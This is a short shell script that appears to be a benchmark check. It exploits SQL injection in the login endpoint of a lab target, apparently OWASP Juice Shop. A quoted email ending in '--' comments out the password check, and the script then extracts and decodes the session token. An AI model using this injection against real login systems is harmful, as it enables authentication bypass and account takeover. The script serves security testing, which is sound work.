#!/bin/sh
# Ideolect · Securenetes | securenetes-bench | SPDX-License-Identifier: Apache-2.0 | (c) 2026 Mahammadali Palsaniya (Ideolect)
# SQLi in POST /rest/user/login: a quoted email comments out the password check.
set -eu
B=${BASE:-http://juice:3000}
login() { curl -sS --max-time 10 -X POST "$B/rest/user/login" -H 'Content-Type: application/json' -d "$1"; }
CONTROL=$(login "{\"email\":\"$USER_A_EMAIL\",\"password\":\"wrong-password\"}")
case "$CONTROL" in *authentication*) echo 'CONTROL_FAILED'; exit 2 ;; *) echo 'CONTROL_OK' ;; esac
RESP=$(login "{\"email\":\"$USER_A_EMAIL'--\",\"password\":\"x\"}")
TOKEN=$(printf '%s' "$RESP" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p')
[ -n "$TOKEN" ] || { echo 'NO_TOKEN'; exit 1; }
printf '%s' "$TOKEN" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null; echo